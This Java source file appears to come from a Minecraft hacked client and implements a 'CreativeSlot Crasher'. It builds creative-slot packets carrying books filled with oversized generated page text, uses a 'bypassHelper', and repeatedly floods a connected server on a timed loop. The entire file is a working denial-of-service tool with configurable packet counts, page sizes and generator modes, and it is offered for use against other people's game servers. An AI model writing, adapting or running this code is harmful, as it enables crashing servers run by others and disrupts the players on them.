package us.whitedev.crashers.impl;

import de.florianmichael.vialoadingbase.ViaLoadingBase;
import java.util.ArrayList;
import java.util.List;
import java.util.Locale;
import java.util.Optional;
import java.util.concurrent.Executors;
import java.util.concurrent.ScheduledExecutorService;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicInteger;
import net.minecraft.nbt.CompoundTag;
import net.minecraft.nbt.ListTag;
import net.minecraft.nbt.StringTag;
import net.minecraft.nbt.Tag;
import net.minecraft.network.protocol.game.ServerboundSetCreativeModeSlotPacket;
import net.minecraft.world.item.Items;
import us.whitedev.crashers.Crasher;
import us.whitedev.gui.clickgui.ClickGui;
import us.whitedev.helpers.PacketHelper;
import us.whitedev.protocol.XynisProtocol;
import us.whitedev.protocol.components.data.DataComponents;
import us.whitedev.protocol.components.data.impl.DataWritableBookContent;
import us.whitedev.protocol.components.data.impl.DataWrittenBookContent;
import us.whitedev.protocol.components.data.impl.Filterable;
import us.whitedev.protocol.components.objects.ItemStack;
import us.whitedev.protocol.components.objects.ItemType;
import us.whitedev.protocol.packets.PacketCodec;
import us.whitedev.protocol.packets.play.PacketCreativeSlot;
import us.whitedev.utils.OptionType;
import us.whitedev.utils.OptionUtil;

public class Creative1
implements Crasher {
    private static final String METHOD_NAME = "Creative1";
    private boolean enabled = false;
    private ScheduledExecutorService executorService;

    @Override
    public void onMethod(String[] args) {
        PacketCreativeSlot dataPacket;
        ServerboundSetCreativeModeSlotPacket nbtPacket;
        int packets = Integer.parseInt(args[2]);
        int chars = Integer.parseInt(args[3]);
        int pages = Integer.parseInt(args[4]);
        String genType = args[5].toLowerCase(Locale.ROOT);
        String bookType = args[6].toLowerCase(Locale.ROOT);
        long threadSleep = Long.parseLong(args[7]);
        int loopAmount = Integer.parseInt(args[8]);
        this.setEnabled(true);
        if (this.executorService != null && !this.executorService.isShutdown()) {
            this.executorService.shutdownNow();
            msgHelper.sendMessage("Previous attack &cstopped&7!", true);
        }
        msgHelper.sendMessage("Starting crashing with &f" + (ClickGui.IS_VISIBLE ? this.getName() : "******"), true);
        int protocol = ViaLoadingBase.getInstance().getTargetVersion().getVersion();
        if (XynisProtocol.SUPPORTED_PROTOCOLS.contains(protocol)) {
            nbtPacket = null;
            dataPacket = this.getDataBookPacket(pages, chars, genType, bookType, protocol);
        } else {
            dataPacket = null;
            nbtPacket = this.getNBTBookPacket(pages, chars, genType, bookType);
        }
        AtomicInteger check = new AtomicInteger(0);
        this.executorService = Executors.newSingleThreadScheduledExecutor();
        Runnable clickTask = () -> {
            if (!this.enabled || check.get() == loopAmount || mc.getConnection() == null || !mc.getConnection().getConnection().isConnected()) {
                this.executorService.shutdown();
                this.setEnabled(false);
                msgHelper.sendMessage("Attack &asuccessful &7finished!", true);
            } else if (dataPacket != null) {
                PacketCodec.sendPacket(dataPacket, packets);
            } else {
                for (int i = 0; i < packets; ++i) {
                    PacketHelper.send(nbtPacket);
                }
            }
            check.getAndIncrement();
        };
        this.executorService.scheduleAtFixedRate(clickTask, 0L, threadSleep, TimeUnit.MILLISECONDS);
    }

    private ServerboundSetCreativeModeSlotPacket getNBTBookPacket(int pages, int chars, String genType, String bookType) {
        StringBuilder s = new StringBuilder();
        s.append(bypassHelper.generateString(chars, genType));
        CompoundTag comp = new CompoundTag();
        ListTag list = new ListTag();
        for (int i = 0; i < pages; ++i) {
            list.add(new StringTag(s.toString()));
        }
        comp.putString("author", "0whitedev");
        comp.putString("title", "madeq");
        comp.putByte("resolved", (byte)1);
        comp.put("pages", list);
        net.minecraft.world.item.ItemStack itemStack = new net.minecraft.world.item.ItemStack(bookType.equals("normal") ? Items.WRITABLE_BOOK : Items.WRITTEN_BOOK, 1, Optional.of(comp));
        return new ServerboundSetCreativeModeSlotPacket(20, itemStack);
    }

    private PacketCreativeSlot getDataBookPacket(int pages, int chars, String genType, String bookType, int protocol) {
        if (bookType.equals("normal")) {
            StringBuilder s = new StringBuilder();
            s.append(bypassHelper.generateString(chars, genType));
            ArrayList<Filterable<String>> pagesList = new ArrayList<Filterable<String>>();
            for (int i = 0; i < pages; ++i) {
                pagesList.add(new Filterable<Object>(s.toString(), null));
            }
            DataWritableBookContent dataWritableBookContent = new DataWritableBookContent(pagesList);
            DataComponents dataComponents = new DataComponents();
            dataComponents.put(dataWritableBookContent);
            ItemStack itemStack = new ItemStack(ItemType.WRITABLE_BOOK.getId(protocol), 1, dataComponents);
            return new PacketCreativeSlot(protocol, 20, itemStack);
        }
        CompoundTag pageText = bypassHelper.convert(bypassHelper.generateString(chars, genType));
        ArrayList<Filterable<Tag>> pagesList = new ArrayList<Filterable<Tag>>();
        for (int i = 0; i < pages; ++i) {
            pagesList.add(new Filterable<Object>(pageText, null));
        }
        DataWrittenBookContent dataWrittenBookContent = new DataWrittenBookContent(new Filterable<Object>("madeq", null), "0whitedev", 1, pagesList, true);
        DataComponents dataComponents = new DataComponents();
        dataComponents.put(dataWrittenBookContent);
        ItemStack itemStack = new ItemStack(ItemType.WRITTEN_BOOK.getId(protocol), 1, dataComponents);
        return new PacketCreativeSlot(protocol, 20, itemStack);
    }

    @Override
    public String getName() {
        return METHOD_NAME;
    }

    @Override
    public boolean getEnabled() {
        return this.enabled;
    }

    @Override
    public void setEnabled(boolean bool) {
        this.enabled = bool;
    }

    @Override
    public String getArgsUsage() {
        return "packets[100], chars[100], pages[10], generator[modern], item[saved], thread-sleep[1500(milliseconds)], loop-amount[10]";
    }

    @Override
    public List<OptionUtil> getOptions() {
        return List.of(new OptionUtil("Packets", OptionType.INTEGER), new OptionUtil("Chars", OptionType.INTEGER), new OptionUtil("Pages", OptionType.INTEGER), new OptionUtil("Generator", OptionType.LIST, new String[]{"Default", "Boost1", "Boost2", "Modern1", "Modern2", "Hard"}), new OptionUtil("Item", OptionType.LIST, new String[]{"Normal", "Saved"}), new OptionUtil("Thread Sleep", OptionType.INTEGER), new OptionUtil("Loop Amount", OptionType.INTEGER));
    }

    @Override
    public String getDescription() {
        return "CreativeSlot Crasher [book]";
    }
}
